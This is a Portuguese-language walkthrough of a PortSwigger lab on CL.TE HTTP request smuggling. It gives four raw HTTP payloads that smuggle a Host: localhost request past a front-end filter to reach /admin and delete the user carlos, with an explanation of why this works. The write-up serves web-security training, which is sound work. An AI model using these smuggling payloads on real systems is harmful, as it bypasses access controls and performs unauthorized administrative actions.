# Lab 06 — Exploiting HTTP request smuggling to bypass front-end security controls, CL.TE vulnerability

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/request-smuggling/exploiting/lab-bypass-front-end-controls-cl-te  
**Categoria:** HTTP Request Smuggling

## Objetivo
Acessar o painel `/admin` (bloqueado pelo front-end para IPs externos) e deletar o usuário `carlos` usando CL.TE smuggling com `Host: localhost`.

## Vulnerabilidade
**CL.TE com bypass de controle de acesso**: O front-end bloqueia requisições diretas para `/admin` de IPs não-localhost. Porém, as requisições smuggladas chegam ao back-end sem passar pela camada de controle do front-end. Incluindo `Host: localhost` na requisição smugglada, o back-end a trata como requisição local privilegiada.

## Configuração do Burp Suite
- "Update Content-Length" pode estar habilitado (ajuste o CL conforme o payload)
- Protocolo: HTTP/1
- Enviar cada payload **duas vezes**

## Passos para resolver
1. Tente acessar `/admin` diretamente → 401 Unauthorized
2. Envie o Passo 2 (bypass simples) duas vezes → ainda bloqueado
3. Envie o Passo 3 (com `Host: localhost`) duas vezes → segunda resposta mostra painel admin
4. Inspecione os links de admin no HTML retornado
5. Envie o Passo 4 (deletar carlos) duas vezes → lab resolvido

## Payload HTTP Raw

### Passo 1: Verificar bloqueio (resultado: 401)
```http
GET /admin HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
```

### Passo 2: Bypass simples (ainda bloqueado — sem Host: localhost)
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 37
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-Ignore: X
```

### Passo 3: Bypass com Host: localhost (enviar DUAS vezes)
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 116
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

### Passo 4: Deletar carlos (enviar DUAS vezes)
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 139
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

## Por que funciona
- O front-end verifica o `Host` da requisição externa (não-localhost) e bloqueia `/admin`
- A requisição smugglada nunca passa pelo filtro do front-end — chega diretamente ao back-end
- O back-end recebe `Host: localhost` na requisição smugglada e a trata como interna/privilegiada
- `Content-Length: 10` no payload smugglado é necessário para que o back-end absorva o `x=` e não concatene o início da próxima requisição de forma errada
- Enviando duas vezes: primeira resposta é normal; segunda resposta entrega o conteúdo de `/admin` (ou executa o delete)
